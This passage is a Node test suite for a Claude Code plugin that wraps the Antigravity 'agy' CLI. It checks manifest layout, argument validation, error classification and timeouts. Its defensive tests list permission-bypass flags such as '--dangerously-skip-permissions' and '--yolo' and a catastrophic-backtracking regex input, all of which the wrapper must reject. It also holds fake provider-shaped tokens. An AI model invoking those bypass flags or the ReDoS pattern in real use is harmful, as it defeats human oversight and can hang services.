import assert from 'node:assert/strict';
import { spawn, spawnSync } from 'node:child_process';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';

import {
  AUTO_UNAVAILABLE_PATTERNS,
  EXIT,
  READ_ONLY_SETTINGS,
  READ_ONLY_URL_SETTINGS,
  classifyOutcome,
  evaluateAutoSupport,
  getWslInfo,
  isWsl,
  isWslWindowsMount,
  killProcessTree,
  loadPluginUserConfig,
  parseModelsOutput,
  parseRunArgs,
  parseSemver,
  redactAuthUrl,
  resolveAgyBinary,
  usageText,
  validateDirectoryPath,
  validateFilePath,
} from '../scripts/agy.mjs';
import { acquireConversationLock, appendRunEntry, findLastRun, listRuns } from '../scripts/lib/journal.mjs';
import { resolveModelAlias } from '../scripts/lib/models.mjs';
import { collectGitDiffContext, createIsolatedSnapshot, redactSecrets } from '../scripts/lib/review.mjs';
import { validateSchemaSupport } from '../scripts/lib/schema-validate.mjs';
import { hasNestedQuantifier, isDangerousPath, readJsonSafe } from '../scripts/lib/util.mjs';
import {
  loadClaudePermissions,
  translateClaudePermissionRule,
} from '../scripts/lib/permissions.mjs';

const THIS_DIR = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(THIS_DIR, '..');
const AGY_WRAPPER = path.join(REPO_ROOT, 'scripts', 'agy.mjs');
const FAKE_AGY = path.join(THIS_DIR, 'fake-agy.mjs');
// Assembled at runtime so no provider-shaped token sits in a repository blob
// where GitHub secret scanning or push protection would flag it.
const FAKE_GH_TOKEN = ['ghp_', 'abcdefghijklmnopqrstuvwxyz1234567890'].join('');
const FAKE_GCP_KEY = ['AIza', 'SyDaGmWKa4JsXZ-HjGw7ISLn_3namBGewQe'].join('');

function baseEnv(extra = {}) {
  return {
    ...process.env,
    AGY_BIN: FAKE_AGY,
    CLAUDE_AGY_TEST_ISOLATED: '1',
    AGY_TEST_PLATFORM: 'win32',
    AGY_TEST_OS_RELEASE: '10.0.26100',
    FAKE_AGY_VERSION: 'agy version 1.5.16',
    ...extra,
  };
}

function makeTempDir(prefix = 'claude-agy-test-') {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function removeTempDir(dir) {
  for (let attempt = 0; attempt < 5; attempt += 1) {
    try {
      fs.rmSync(dir, { recursive: true, force: true });
      return;
    } catch {
      Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, 50);
    }
  }
}

async function withTempDir(fn) {
  const dir = makeTempDir();
  try {
    return await fn(dir);
  } finally {
    removeTempDir(dir);
  }
}

function writePromptFile(dir, content, name = 'prompt.md') {
  const filePath = path.join(dir, name);
  fs.writeFileSync(filePath, content, 'utf8');
  return filePath;
}

function runWrapperAsync(args, opts = {}) {
  const timeoutMs = opts.timeoutMs ?? 30000;
  return new Promise((resolve, reject) => {
    const startedAt = Date.now();
    const env = opts.rawEnv ? opts.rawEnv : baseEnv(opts.env);
    const child = spawn(process.execPath, [AGY_WRAPPER, ...args], {
      cwd: opts.cwd ?? REPO_ROOT,
      env,
      shell: false,
      windowsHide: true,
      stdio: ['pipe', 'pipe', 'pipe'],
    });
    let settled = false;
    const timer = setTimeout(() => {
      if (settled) return;
      settled = true;
      void killProcessTree(child);
      reject(new Error(`runWrapperAsync timed out after ${timeoutMs}ms: ${args.join(' ')}`));
    }, timeoutMs);
    timer.unref?.();

    const outChunks = [];
    const errChunks = [];
    child.stdout.on('data', (c) => outChunks.push(c));
    child.stderr.on('data', (c) => errChunks.push(c));
    child.on('error', (err) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      reject(err);
    });
    child.on('close', (code, signal) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      const stdout = Buffer.concat(outChunks).toString('utf8');
      const stderr = Buffer.concat(errChunks).toString('utf8');
      let json = null;
      try {
        json = JSON.parse(stdout.trim());
      } catch {}
      resolve({
        code,
        signal,
        stdout,
        stderr,
        json,
        durationMs: Date.now() - startedAt,
      });
    });
    if (opts.stdin !== undefined) {
      child.stdin.write(opts.stdin);
    }
    child.stdin.end();
  });
}

function readSpawnLog(markerPath) {
  if (!fs.existsSync(markerPath)) return [];
  return fs
    .readFileSync(markerPath, 'utf8')
    .split(/\r?\n/)
    .filter(Boolean)
    .map((line) => JSON.parse(line));
}

function isPidAlive(pid) {
  try {
    process.kill(pid, 0);
    return true;
  } catch (err) {
    return err?.code === 'EPERM';
  }
}

async function waitForCondition(pred, timeoutMs = 5000, intervalMs = 50) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    if (pred()) return true;
    await new Promise((r) => setTimeout(r, intervalMs));
  }
  return pred();
}

function runGit(cwd, args) {
  const env = { ...process.env };
  delete env.GIT_DIR;
  delete env.GIT_WORK_TREE;
  delete env.GIT_INDEX_FILE;
  delete env.GIT_PREFIX;
  const res = spawnSync('git', args, {
    cwd,
    env,
    shell: false,
    windowsHide: true,
    encoding: 'utf8',
    timeout: 15000,
  });
  assert.equal(res.status, 0, `git ${args.join(' ')} failed: ${res.stderr || res.stdout}`);
  return res.stdout;
}

function initGitRepo(repoDir, initialFiles) {
  runGit(repoDir, ['init']);
  runGit(repoDir, ['config', 'user.name', 'Test User']);
  runGit(repoDir, ['config', 'user.email', 'test@example.com']);
  runGit(repoDir, ['config', 'commit.gpgsign', 'false']);
  runGit(repoDir, ['config', 'core.autocrlf', 'false']);
  for (const [rel, content] of Object.entries(initialFiles)) {
    const full = path.join(repoDir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content, 'utf8');
  }
  runGit(repoDir, ['add', '-A']);
  runGit(repoDir, ['commit', '-m', 'initial commit']);
}

// ---------------------------------------------------------------------------
// 1. Plugin manifest & strict Agent Skills spec compliance checks
// ---------------------------------------------------------------------------
function parseSkillFrontmatter(rawMarkdown, fileLabel) {
  const text = rawMarkdown.replace(/^\uFEFF/, '');
  const m = text.match(/^---[ \t]*\r?\n([\s\S]*?)\r?\n---[ \t]*(?:\r?\n|$)/);
  assert.ok(m, `${fileLabel}: missing YAML frontmatter block`);
  const fmLines = m[1].split(/\r?\n/);
  const keys = [];
  const entries = new Map();
  let curKey = null;

  for (const line of fmLines) {
    if (!line.trim() || /^\s*#/.test(line)) continue;
    const topMatch = /^([A-Za-z0-9_-]+)[ \t]*:[ \t]*(.*)$/.exec(line);
    if (topMatch) {
      curKey = topMatch[1];
      assert.equal(entries.has(curKey), false, `${fileLabel}: duplicate frontmatter key "${curKey}"`);
      keys.push(curKey);
      entries.set(curKey, { inline: topMatch[2].trim(), children: [] });
    } else if (curKey !== null && /^[ \t]+/.test(line)) {
      entries.get(curKey).children.push(line);
    } else {
      assert.fail(`${fileLabel}: malformed frontmatter line: ${line}`);
    }
  }

  const getScalarString = (key) => {
    const rec = entries.get(key);
    if (!rec) return null;
    const isList = rec.inline === '' && rec.children.some((c) => /^\s*-\s+/.test(c));
    if (isList) return { isList: true, value: null };
    if (rec.inline === '>' || rec.inline === '|') {
      const joined = rec.children.map((c) => c.trim()).filter(Boolean).join(rec.inline === '|' ? '\n' : ' ');
      return { isList: false, value: joined };
    }
    let val = rec.inline;
    if ((val.startsWith('"') && val.endsWith('"')) || (val.startsWith("'") && val.endsWith("'"))) {
      val = val.slice(1, -1);
    }
    if (rec.children.length > 0 && !rec.children.some((c) => /^\s*[A-Za-z0-9_-]+\s*:/.test(c))) {
      val = `${val} ${rec.children.map((c) => c.trim()).join(' ')}`.trim();
    }
    return { isList: false, value: val };
  };

  return { keys, entries, getScalarString, body: text.slice(m[0].length) };
}

test('1. Plugin manifest, portable skill fields, native migration lock, and clean repository layout', () => {
  const pluginDir = path.join(REPO_ROOT, '.claude-plugin');
  const pluginEntries = fs.readdirSync(pluginDir).sort();
  assert.ok(pluginEntries.includes('plugin.json'), '.claude-plugin/ must contain plugin.json');
  for (const entry of pluginEntries) {
    assert.ok(
      entry === 'plugin.json' || entry === 'icon.png' || entry === 'marketplace.json' || entry === 'types',
      `.claude-plugin/ must contain only plugin.json, icon.png, optional marketplace.json, and Claude-generated types/, found: ${entry}`,
    );
  }

  const manifest = JSON.parse(fs.readFileSync(path.join(pluginDir, 'plugin.json'), 'utf8'));
  assert.equal(manifest.name, 'agy');
  assert.equal(manifest.displayName, 'Antigravity (AGY)');
  assert.equal(manifest.repository, 'https://github.com/developingchet/claude-agy');
  assert.deepEqual(manifest.network?.hosts, []);
  const marketplace = JSON.parse(fs.readFileSync(path.join(pluginDir, 'marketplace.json'), 'utf8'));
  assert.ok(marketplace.plugins.some((p) => p.name === 'agy' && p.source === './'));
  assert.equal(typeof manifest.version, 'string');
  assert.equal(typeof manifest.description, 'string');
  assert.equal(manifest.icon, './.claude-plugin/icon.png');
  assert.equal(manifest.types, './types/index.d.ts');
  // Strict manifest validation refuses empty option labels, so default_effort keeps
  // only a free-form default; the allowed levels are documented in title/description.
  assert.equal(manifest.userConfig?.default_effort?.options, undefined);
  assert.equal(manifest.userConfig?.default_effort?.default, '');
  assert.deepEqual(manifest.userConfig?.default_transport?.options, ['stream-json', 'acp']);
  assert.deepEqual(manifest.userConfig?.sync_claude_permissions?.options, ['off', 'deny-ask', 'all']);

  const typesPath = path.join(REPO_ROOT, 'types', 'index.d.ts');
  assert.equal(fs.existsSync(typesPath), true, 'types/index.d.ts must exist');
  const typesSrc = fs.readFileSync(typesPath, 'utf8');
  assert.match(typesSrc, /declare\s+module\s+['"]claude-code['"]/);
  assert.match(typesSrc, /interface\s+PluginState\s*\{[\s\S]*?\bagy\s*:\s*\{[\s\S]*?\bruns\s*:/);

  const skillsRoot = path.join(REPO_ROOT, 'skills');
  const skillDirs = fs
    .readdirSync(skillsRoot, { withFileTypes: true })
    .filter((ent) => ent.isDirectory())
    .map((ent) => ent.name)
    .sort();
  assert.ok(skillDirs.includes('delegate'), 'skills/delegate must exist');
  assert.ok(skillDirs.includes('migrate'), 'skills/migrate must exist');

  const OFFICIAL_SPEC_KEYS = new Set([
    'name',
    'description',
    'license',
    'compatibility',
    'metadata',
    'allowed-tools',
  ]);

  for (const skillDirName of skillDirs) {
    const skillDir = path.join(skillsRoot, skillDirName);
    const skillPath = path.join(skillDir, 'SKILL.md');
    assert.equal(fs.existsSync(skillPath), true, `Missing SKILL.md in skills/${skillDirName}`);
    const skillText = fs.readFileSync(skillPath, 'utf8');
    const lines = skillText.split(/\r?\n/);
    assert.ok(lines.length < 500, `skills/${skillDirName}/SKILL.md must be <500 lines (got ${lines.length})`);

    const fm = parseSkillFrontmatter(skillText, `skills/${skillDirName}/SKILL.md`);

    if (skillDirName === 'migrate') {
      assert.equal(fm.getScalarString('disable-model-invocation')?.value, 'true');
    }
    for (const key of fm.keys) {
      if (skillDirName === 'migrate' && key === 'disable-model-invocation') continue;
      assert.ok(
        OFFICIAL_SPEC_KEYS.has(key),
        `skills/${skillDirName}/SKILL.md contains non-spec frontmatter key "${key}" (allowed: ${[...OFFICIAL_SPEC_KEYS].join(', ')})`,
      );
    }

    // name validation
    const nameField = fm.getScalarString('name');
    assert.ok(nameField && !nameField.isList && nameField.value, `skills/${skillDirName}/SKILL.md must specify string "name"`);
    assert.equal(nameField.value, skillDirName, `skills/${skillDirName}/SKILL.md name must match directory`);
    assert.ok(nameField.value.length <= 64, `skills/${skillDirName}/SKILL.md name must be <= 64 chars`);
    assert.match(nameField.value, /^[a-z0-9-]+$/, `skills/${skillDirName}/SKILL.md name must be lowercase [a-z0-9-]`);
    assert.ok(
      !nameField.value.startsWith('-') && !nameField.value.endsWith('-') && !nameField.value.includes('--'),
      `skills/${skillDirName}/SKILL.md name must not have leading, trailing, or double hyphens`,
    );

    // description validation (1-1024 chars)
    const descField = fm.getScalarString('description');
    assert.ok(descField && !descField.isList && typeof descField.value === 'string', `skills/${skillDirName}/SKILL.md must specify string "description"`);
    assert.ok(
      descField.value.length >= 1 && descField.value.length <= 1024,
      `skills/${skillDirName}/SKILL.md description must be 1-1024 chars (got ${descField.value.length})`,
    );

    // compatibility validation (1-500 chars)
    const compatField = fm.getScalarString('compatibility');
    assert.ok(compatField && !compatField.isList && typeof compatField.value === 'string', `skills/${skillDirName}/SKILL.md must specify string "compatibility"`);
    assert.ok(
      compatField.value.length >= 1 && compatField.value.length <= 500,
      `skills/${skillDirName}/SKILL.md compatibility must be 1-500 chars (got ${compatField.value.length})`,
    );

    // allowed-tools is optional; when present it must be a space-delimited string.
    const allowedField = fm.getScalarString('allowed-tools');
    if (allowedField) {
      assert.equal(allowedField.isList, false, `skills/${skillDirName}/SKILL.md "allowed-tools" must be a space-delimited string, not a YAML list`);
      assert.ok(
        typeof allowedField.value === 'string' && allowedField.value.trim().length > 0,
        `skills/${skillDirName}/SKILL.md "allowed-tools" must be a non-empty string`,
      );
    }

    // Every relative references/... markdown link must exist on disk
    const refLinkRe = /\[[^\]]*\]\((references\/[^)#\s]+)(?:#[^)\s]*)?\)/g;
    let refMatch;
    while ((refMatch = refLinkRe.exec(skillText)) !== null) {
      const targetRef = path.resolve(skillDir, refMatch[1]);
      assert.equal(
        fs.existsSync(targetRef),
        true,
        `skills/${skillDirName}/SKILL.md links to missing reference file: ${refMatch[1]}`,
      );
    }

    // Official 1st-party Antigravity, Claude Code, and Agent Skills docs must be linked
    assert.match(skillText, /https:\/\/antigravity\.google\/docs\b/i, `skills/${skillDirName}/SKILL.md must link official Antigravity docs`);
    assert.match(skillText, /https:\/\/code\.claude\.com\/docs\b/i, `skills/${skillDirName}/SKILL.md must link official Claude Code docs`);
    assert.match(skillText, /https:\/\/agentskills\.io\/specification\b/i, `skills/${skillDirName}/SKILL.md must link official Agent Skills specification`);
  }

  // Delegate-specific runtime contract checks
  const delegateSkillText = fs.readFileSync(path.join(skillsRoot, 'delegate', 'SKILL.md'), 'utf8');
  assert.ok(
    delegateSkillText.includes('${CLAUDE_PLUGIN_ROOT}/scripts/agy.mjs'),
    'skills/delegate/SKILL.md must reference ${CLAUDE_PLUGIN_ROOT}/scripts/agy.mjs',
  );

  // Ensure --dangerously-skip-permissions is never instructed in fenced code blocks
  // and any prose mention explicitly forbids it.
  const fencedBlocks = delegateSkillText.match(/```[\s\S]*?```/g) ?? [];
  for (const block of fencedBlocks) {
    assert.ok(
      !block.includes('--dangerously-skip-permissions'),
      'SKILL.md code blocks must never instruct --dangerously-skip-permissions',
    );
  }
  for (const line of delegateSkillText.split(/\r?\n/)) {
    if (line.includes('--dangerously-skip-permissions')) {
      assert.match(
        line,
        /\bnever\b|\bdo not\b|\bforbid/i,
        `Any mention of --dangerously-skip-permissions must be an explicit prohibition: ${line}`,
      );
    }
  }

  // Validate Claude Code Mod hooks layout (dynamic $.agent.register only — zero static agents/)
  const hooksDir = path.join(REPO_ROOT, 'hooks');
  assert.equal(fs.existsSync(hooksDir), true, 'hooks/ directory must exist for Claude Code Mod');
  const hooksJsonPath = path.join(hooksDir, 'hooks.json');
  const registerMjsPath = path.join(hooksDir, 'register.mjs');
  assert.equal(fs.existsSync(hooksJsonPath), true, 'hooks/hooks.json must exist');
  assert.equal(fs.existsSync(registerMjsPath), true, 'hooks/register.mjs must exist');
  const hooksJson = JSON.parse(fs.readFileSync(hooksJsonPath, 'utf8'));
  assert.deepEqual(hooksJson, { modules: ['./register.mjs'] }, 'hooks/hooks.json must declare only ["./register.mjs"]');

  for (const forbidden of ['agents', '.mcp.json', 'node_modules']) {
    assert.equal(
      fs.existsSync(path.join(REPO_ROOT, forbidden)),
      false,
      `${forbidden} must not exist in plugin repository`,
    );
  }
});

// ---------------------------------------------------------------------------
// 2. Forbidden flags & invalid inputs rejected upfront (exit 1, never spawned)
// ---------------------------------------------------------------------------
test('2. Forbidden flags, bad --resume, and invalid --json-schema rejected upfront without spawning agy', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Inspect this repository.');
    const cases = [
      ['--dangerously-skip-permissions'],
      ['--yolo'],
      ['--mode', 'accept-edits'],
      ['--mode', 'plan'],
      ['--settings', '{"toolPermission":"allow"}'],
      ['--resume', 'conv with spaces'],
      ['--resume', '-leading-dash'],
      ['--json-schema', '"string"'],
      ['--json-schema', '{"type":"array"}'],
      ['--json-schema', '{"type":"string"}'],
      ['--json-schema', '{"type":"object","properties":{"n":{"$ref":"#/$defs/n"}}}'],
      ['--json-schema', '{"type":"object","properties":{"s":{"type":"string","pattern":"((a+))+$"}}}'],
      ['--json-schema', '{"type":"object","properties":{"s":{"type":"string","pattern":"[unterminated"}}}'],
      ['--json-schema', '{"type":"object","properties":{"a":{"type":"array","items":[{"type":"string"}]}}}'],
      ['--isolated', '--diff'],
    ];

    for (let i = 0; i < cases.length; i += 1) {
      const marker = path.join(dir, `spawn-marker-${i}.log`);
      const res = await runWrapperAsync(
        ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', ...cases[i]],
        { env: { FAKE_AGY_SPAWN_MARKER: marker } },
      );
      assert.equal(res.code, EXIT.USAGE_ERROR, `Expected exit 1 for ${cases[i].join(' ')}`);
      assert.equal(res.json?.status, 'USAGE_ERROR');
      assert.equal(res.json?.ok, false);
      assert.equal(
        fs.existsSync(marker),
        false,
        `fake-agy must never be spawned for rejected args: ${cases[i].join(' ')}`,
      );
    }
  });
});

// ---------------------------------------------------------------------------
// 3. Unsupported Auto preflight (exit 17, AUTO_UNAVAILABLE)
// ---------------------------------------------------------------------------
test('3. Unsupported Auto OS/CLI combinations fail preflight with exit 17', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Run in auto mode.');
    const cases = [
      {
        name: 'Windows 10 (build 19045)',
        env: { AGY_TEST_PLATFORM: 'win32', AGY_TEST_OS_RELEASE: '10.0.19045', FAKE_AGY_VERSION: '1.5.16' },
      },
      {
        name: 'Windows 11 23H2 (build 22631)',
        env: { AGY_TEST_PLATFORM: 'win32', AGY_TEST_OS_RELEASE: '10.0.22631', FAKE_AGY_VERSION: '1.5.16' },
      },
      {
        name: 'Windows 11 24H2 + old agy 1.3.9',
        env: { AGY_TEST_PLATFORM: 'win32', AGY_TEST_OS_RELEASE: '10.0.26100', FAKE_AGY_VERSION: '1.3.9' },
      },
      {
        name: 'Linux + old agy 1.3.4',
        env: { AGY_TEST_PLATFORM: 'linux', AGY_TEST_OS_RELEASE: '6.8.0', FAKE_AGY_VERSION: '1.3.4' },
      },
    ];

    for (let i = 0; i < cases.length; i += 1) {
      const marker = path.join(dir, `preflight-marker-${i}.log`);
      const res = await runWrapperAsync(
        ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
        { env: { ...cases[i].env, FAKE_AGY_SPAWN_MARKER: marker } },
      );
      assert.equal(res.code, EXIT.AUTO_UNAVAILABLE, `Expected exit 17 for ${cases[i].name}`);
      assert.equal(res.json?.status, 'AUTO_UNAVAILABLE');
      assert.equal(res.json?.ok, false);

      const spawns = readSpawnLog(marker);
      assert.equal(spawns.length, 1, `Only --version should run for ${cases[i].name}`);
      assert.deepEqual(spawns[0].argv, ['--version']);
    }
  });
});

// ---------------------------------------------------------------------------
// 4. Unsupported Auto runtime stderr fallback kill-switch (exit 17)
// ---------------------------------------------------------------------------
test('4. Runtime stderr fallback warning before step_update kills child promptly and exits 17 without retry', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Trigger auto fallback.');
    const marker = path.join(dir, 'fallback-marker.log');

    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      {
        env: {
          FAKE_AGY_SCENARIO: 'auto_fallback_before_step',
          FAKE_AGY_SPAWN_MARKER: marker,
        },
      },
    );

    assert.equal(res.code, EXIT.AUTO_UNAVAILABLE);
    assert.equal(res.json?.status, 'AUTO_UNAVAILABLE');
    assert.equal(res.json?.ok, false);
    assert.ok(res.durationMs < 8000, `Expected prompt kill (<8s), took ${res.durationMs}ms`);

    const spawns = readSpawnLog(marker);
    assert.equal(spawns.length, 3, 'Should run --version, the /config Auto probe, and one stream-json attempt (no retries)');
    assert.deepEqual(spawns[0].argv, ['--version']);
    assert.ok(spawns[1].argv.includes('/config'));
    const runSpawn = spawns[2];
    assert.ok(runSpawn.argv.includes('--mode') && runSpawn.argv.includes('auto'));
    assert.ok(!runSpawn.argv.includes('--dangerously-skip-permissions'));
    assert.ok(!runSpawn.argv.includes('--yolo'));
  });
});

// ---------------------------------------------------------------------------
// 5. Post-step stderr false-positive guard (exit 0)
// ---------------------------------------------------------------------------
test('5. Stderr fallback substring emitted after step_update does not trigger false-positive abort', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Read documentation.');
    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'post_step_stderr_false_positive' } },
    );

    assert.equal(res.code, EXIT.SUCCESS);
    assert.equal(res.json?.ok, true);
    assert.equal(res.json?.status, 'SUCCESS');
    assert.match(res.json?.response ?? '', /Completed after step_update/);
  });
});

// ---------------------------------------------------------------------------
// 5b. Documented nested stream-json envelope ({ event, <event>: payload })
// ---------------------------------------------------------------------------
test('5b. Nested stream-json envelope parses init, step_update and result payloads', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Use the documented envelope.');
    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'nested_envelope' } },
    );

    assert.equal(res.code, EXIT.SUCCESS, res.stdout);
    assert.equal(res.json?.status, 'SUCCESS');
    assert.equal(res.json?.conversation_id, 'conv-nested-1');
    assert.equal(res.json?.model, 'gemini-3-pro');
    assert.equal(res.json?.response, 'Nested envelope works.');
    assert.equal(res.json?.usage?.output_tokens, 7);
  });
});

// ---------------------------------------------------------------------------
// 6. Permission soft-denial overrides agy exit 0 (exit 15)
// ---------------------------------------------------------------------------
test('6a. Permission denied_actions on exit 0 yields exit 15 while preserving partial response', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Run blocked action.');
    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'permission_denied_actions' } },
    );

    assert.equal(res.code, EXIT.PERMISSION_DENIED);
    assert.equal(res.json?.ok, false);
    assert.equal(res.json?.status, 'PERMISSION_DENIED');
    assert.deepEqual(res.json?.denied_actions, ['run_command']);
    assert.equal(res.json?.response, 'Partial explanation before command was denied.');
  });
});

test('6b. Soft-denied empty response on exit 0 yields exit 15 and does not write --output-file', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Run auto-denied tool.');
    const outputFile = path.join(dir, 'out', 'envelope.json');
    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--output-file', outputFile],
      { env: { FAKE_AGY_SCENARIO: 'permission_soft_denied_empty' } },
    );

    assert.equal(res.code, EXIT.PERMISSION_DENIED);
    assert.equal(res.json?.ok, false);
    assert.equal(res.json?.status, 'PERMISSION_DENIED');
    assert.equal(res.json?.response, null);
    assert.equal(fs.existsSync(outputFile), false, 'Must not write 0-byte or empty --output-file on empty soft-denial');
  });
});

// ---------------------------------------------------------------------------
// 6c. Soft-denied action with a successful partial response still surfaces exit 15
// ---------------------------------------------------------------------------
test('6c. Soft-denied action on exit 0 preserves the partial response and reports exit 15', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Read what you can.');
    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'soft_denied_success' } },
    );
    assert.equal(res.code, EXIT.PERMISSION_DENIED);
    assert.equal(res.json?.status, 'PERMISSION_DENIED');
    assert.equal(res.json?.response, 'Completed the readable part.');
  });
});

// ---------------------------------------------------------------------------
// 7. CLI_FLAG_ERROR precedence (exit 16)
// ---------------------------------------------------------------------------
test('7. Usage of agy stderr with --dangerously-skip-permissions/--print-timeout classifies strictly as exit 16', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Test CLI flag error precedence.');
    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'cli_flag_error' } },
    );

    assert.equal(res.code, EXIT.CLI_FLAG_ERROR);
    assert.equal(res.json?.status, 'CLI_FLAG_ERROR');
    assert.equal(res.json?.exit_code, 16);
  });
});

// ---------------------------------------------------------------------------
// 8. JSON & stream-json parsing + error taxonomy
// ---------------------------------------------------------------------------
test('8a. Chunked multi-byte UTF-8 NDJSON stream parses response, structured_output, and usage', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Return unicode JSON.');
    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'chunked_utf8_stream' } },
    );

    assert.equal(res.code, EXIT.SUCCESS);
    assert.equal(res.json?.ok, true);
    assert.equal(res.json?.status, 'SUCCESS');
    assert.equal(res.json?.conversation_id, 'conv-utf8-1');
    assert.equal(res.json?.response, 'Done: 🚀 日本語 café — ∑');
    assert.deepEqual(res.json?.structured_output, { ok: true, greeting: 'こんにちは 🚀', count: 42 });
    assert.deepEqual(res.json?.usage, { input_tokens: 123, output_tokens: 45, total_tokens: 168 });
  });
});

test('8b. AGY_ERROR taxonomy (quota, auth, model), host sandbox denial, and empty response', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Test error mapping.');
    const cases = [
      { scenario: 'agy_error_quota', code: EXIT.QUOTA_EXHAUSTED, status: 'QUOTA_EXHAUSTED', agyReason: 'RESOURCE_EXHAUSTED' },
      { scenario: 'agy_error_auth', code: EXIT.AUTH_REQUIRED, status: 'AUTH_REQUIRED', agyReason: 'UNAUTHENTICATED' },
      { scenario: 'agy_error_model', code: EXIT.MODEL_UNAVAILABLE, status: 'MODEL_UNAVAILABLE', agyReason: 'MODEL_NOT_FOUND' },
      { scenario: 'host_sandbox_denied', code: EXIT.AGY_FAILED, status: 'AGY_FAILED', errMatch: /HOST_SANDBOX_DENIED/ },
      { scenario: 'empty_response', code: EXIT.EMPTY_RESPONSE, status: 'EMPTY_RESPONSE' },
    ];

    for (const tc of cases) {
      const res = await runWrapperAsync(
        ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
        { env: { FAKE_AGY_SCENARIO: tc.scenario } },
      );
      assert.equal(res.code, tc.code, `Unexpected exit code for ${tc.scenario}`);
      assert.equal(res.json?.status, tc.status, `Unexpected status for ${tc.scenario}`);
      if (tc.agyReason) {
        assert.equal(res.json?.agy_error?.reason, tc.agyReason);
      }
      if (tc.errMatch) {
        assert.match(res.json?.error ?? '', tc.errMatch);
      }
    }
  });
});

// ---------------------------------------------------------------------------
// 9. Timeouts & partial output (exit 12)
// ---------------------------------------------------------------------------
test('9a. print_timeout with exit 3 yields exit 12 and preserves conversation_id and partial response', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Do a long task.');
    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--timeout', '30'],
      { env: { FAKE_AGY_SCENARIO: 'print_timeout' } },
    );

    assert.equal(res.code, EXIT.TIMEOUT);
    assert.equal(res.json?.status, 'TIMEOUT');
    assert.equal(res.json?.conversation_id, 'conv-timeout-123');
    assert.equal(res.json?.response, 'Partial progress before timeout.');
    assert.equal(res.json?.finished_reason, 'print_timeout');
  });
});

test('9b. Stall watchdog (--stall-timeout 1) kills hung child and exits 12 preserving conversation_id', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Hang silently after init.');
    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--stall-timeout', '1'],
      { env: { FAKE_AGY_SCENARIO: 'stall_hang' } },
    );

    assert.equal(res.code, EXIT.TIMEOUT);
    assert.equal(res.json?.status, 'TIMEOUT');
    assert.equal(res.json?.conversation_id, 'conv-stall-456');
    assert.ok(res.durationMs < 8000, `Stall watchdog took too long: ${res.durationMs}ms`);
  });
});

// ---------------------------------------------------------------------------
// 10. Cancellation & Windows process-tree cleanup
// ---------------------------------------------------------------------------
test('10a. Stall-triggered termination kills both fake-agy child and its spawned Node grandchild', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Spawn grandchild and hang.');
    const childPidFile = path.join(dir, 'child.pid');
    const grandchildPidFile = path.join(dir, 'grandchild.pid');

    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--stall-timeout', '1'],
      {
        env: {
          FAKE_AGY_SCENARIO: 'spawn_grandchild_hang',
          FAKE_AGY_CHILD_PID_FILE: childPidFile,
          FAKE_AGY_GRANDCHILD_PID_FILE: grandchildPidFile,
        },
      },
    );

    assert.equal(res.code, EXIT.TIMEOUT);
    assert.equal(res.json?.conversation_id, 'conv-tree-789');
    assert.ok(fs.existsSync(childPidFile), 'child PID file must exist');
    assert.ok(fs.existsSync(grandchildPidFile), 'grandchild PID file must exist');

    const childPid = Number(fs.readFileSync(childPidFile, 'utf8').trim());
    const grandchildPid = Number(fs.readFileSync(grandchildPidFile, 'utf8').trim());
    assert.ok(Number.isInteger(childPid) && childPid > 0);
    assert.ok(Number.isInteger(grandchildPid) && grandchildPid > 0);

    const bothDead = await waitForCondition(() => !isPidAlive(childPid) && !isPidAlive(grandchildPid), 5000);
